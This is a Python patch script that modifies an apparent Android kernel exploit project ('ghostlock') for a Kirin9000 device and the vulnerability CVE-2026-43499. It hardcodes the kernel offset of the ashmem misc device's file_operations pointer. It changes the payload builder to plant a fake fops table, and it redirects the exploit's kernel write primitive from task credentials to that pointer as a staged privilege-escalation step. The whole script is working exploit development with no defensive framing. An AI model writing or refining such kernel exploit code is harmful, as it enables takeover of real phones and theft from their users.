import re

# 1) expose the ashmem fops slot offset to the native
p_target = r'E:\Kirin9000-43499\ghostlock-app\src\core\kernel\target.h'
s = open(p_target, encoding='utf-8').read()
anchor = '    inline constexpr unsigned long long INIT_TASK_OFF'
add = ('    /* NOP-AN00: miscdevice ashmem_misc lives at _text + 0x3b97708; its\n'
       '     * .fops slot is a writable .data pointer, the safest first write\n'
       '     * target for the PI primitive (L2b of the staged plan). */\n'
       '    inline constexpr unsigned long long ASHMEM_MISC_FOPS_OFF = 0x03b97708ULL;\n\n')
if 'ASHMEM_MISC_FOPS_OFF' not in s:
    s = s.replace(anchor, add + anchor, 1)
open(p_target, 'w', encoding='utf-8', newline='\n').write(s)

# 2) keep the default fops table as the written value (no credential copy)
p_pb = r'E:\Kirin9000-43499\ghostlock-app\src\core\memory\payload_builder.cpp'
t = open(p_pb, encoding='utf-8').read()
old = """        if (request->mode == WriteMode::Credential) {
            layout.fops = credential_fops;
            layout.needs_credential_copy = true;
        }"""
new = """        if (request->mode == WriteMode::Credential) {
            /* L2b: the same primitive plants the fake file_operations table.
             * Keep the default table as the written value and skip the cred
             * copy so the page holds a usable fops table. */
            layout.fops = default_fops;
            layout.needs_credential_copy = false;
        }"""
assert old in t
t = t.replace(old, new, 1)
open(p_pb, 'w', encoding='utf-8', newline='\n').write(t)

# 3) point the first write at the ashmem misc fops slot
p_b = r'E:\Kirin9000-43499\ghostlock-app\src\core\session\backend\cve_2026_43499_backend.cpp'
b = open(p_b, encoding='utf-8').read()
b = b.replace(
    'session, "W2: cred", child_task + ghostlock::profile::task_cred_off(), 2,',
    'session, "W2: cred",\n'
    '                session.addresses.data_alias(\n'
    '                        ghostlock::kernel::KIMAGE_TEXT_BASE +\n'
    '                        ghostlock::kernel::ASHMEM_MISC_FOPS_OFF), 2,')
b = b.replace(
    'session, "W2: cred", child_task + ghostlock::profile::task_comm_off(), 2,'
    ' /* DIAG: comm landing probe */',
    'session, "W2: cred",\n'
    '                session.addresses.data_alias(\n'
    '                        ghostlock::kernel::KIMAGE_TEXT_BASE +\n'
    '                        ghostlock::kernel::ASHMEM_MISC_FOPS_OFF), 2,')
open(p_b, 'w', encoding='utf-8', newline='\n').write(b)
print('first write target -> ashmem_misc.fops, value -> default fops table')
